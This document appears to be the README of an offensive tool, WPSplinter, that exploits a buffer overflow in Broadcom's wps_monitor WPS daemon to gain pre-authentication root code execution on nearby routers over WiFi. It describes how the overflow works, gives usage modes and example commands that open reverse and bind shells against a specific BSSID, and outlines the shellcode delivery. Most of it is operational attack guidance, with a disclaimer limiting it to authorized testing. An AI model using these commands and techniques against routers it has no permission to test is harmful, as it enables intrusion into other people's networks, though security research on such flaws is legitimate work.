# WPSplinter

Pre-authentication remote code execution over WiFi against Broadcom-based routers. No WiFi password required, only proximity.


## Vulnerability

Broadcom's `wps_monitor` daemon handles WPS on many consumer routers. Its EAP-WSC fragment reassembly path contains a buffer overflow: when a client sends a fragmented message, the daemon stores fragments in a fixed 2048-byte buffer but validates incoming data against `declared_len`, a 16-bit value controlled by the attacker, instead of the actual buffer size. Setting `declared_len = 0xFFFF` bypasses the bounds check entirely, and a second fragment overflows into adjacent struct fields including function pointers that execute on the next EAP event.

The overflow is reachable before any authentication. An attacker within WiFi range can achieve root code execution without knowing the network password, the WPS PIN or any credentials.

Based on Quentin Kaiser's [broadcom-wps](https://github.com/qkaiser/broadcom-wps) research. 


## Usage

```
sudo python3 WPSSplinter.py -i <iface> --mode <analyze|check|rce> [options]
```

| Mode | Description |
|---|---|
| `analyze` | Scan all nearby networks and check every WPS-enabled AP |
| `check` | Non-destructive vulnerability check against one AP |
| `rce` | Exploit - deliver shellcode to the target |

RCE payloads:

| Option | Payload |
|---|---|
| *(default)* | Create file `/tmp/wpspwn` on the router |
| `--bindport PORT` | Bind shell - connect with `nc <router_ip> PORT` |
| `--lhost IP --lport PORT` | Reverse shell - start `nc -lvnp PORT` first |


## Examples

```bash
# Scan and check all nearby networks
sudo python3 WPSSplinter.py -i wlan0mon --mode analyze

# Check one AP by SSID
sudo python3 WPSSplinter.py -i wlan0mon -s "MOVISTAR_XXXX" --mode check

# Reverse shell
sudo python3 WPSSplinter.py -i wlan0mon -b CC:ED:DC:90:9F:05 --mode rce --lhost 192.168.1.100 --lport 4444

# Bind shell
sudo python3 WPSSplinter.py -i wlan0mon -b CC:ED:DC:90:9F:05 --mode rce --bindport 31337
```


## Requirements

- Linux with a WiFi adapter supporting monitor mode and frame injection
- Python 3 + [Scapy](https://scapy.net/) (`pip install scapy`)

```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```


## Target

Developed and tested against MitraStar GPT-2541GNAC. Other routers running the same Broadcom `wps_monitor` binary may be exploitable with this same tool: the overflow and struct layout are specific to the binary, not the router model.


## How it works

1. **Scan** - Finds the target AP by BSSID or ESSID (channel-hopping across 1–13)

2. **Handshake** - Authenticates and associates to the AP with a WPS Information Element, then initiates an EAP-WSC session (EAPOL-Start → EAP-Identity → WSC_Start)

3. **Check** - Sends a single fragment declaring `declared_len=0xFFFF`. If the AP replies with FRAG_ACK, the bounds check is bypassed - vulnerability confirmed, no crash

4. **RCE** - Sends two fragments: the first carries shellcode + fake structs inside the buffer, the second overflows past the buffer to overwrite a function pointer with the shellcode address. The next EAP event triggers execution as root

Shellcodes are MIPS32 BE and use `fork()` so the parent `wps_monitor` exits cleanly while the child runs the payload (reverse shell, bind shell or file creation proof).


## Disclaimer

Authorized security testing and research only. Only use against devices you own or have explicit written permission to test. Unauthorized access to computer systems is illegal.


## Credits

- Vulnerability class discovered by [Quentin Kaiser](https://github.com/qkaiser/broadcom-wps)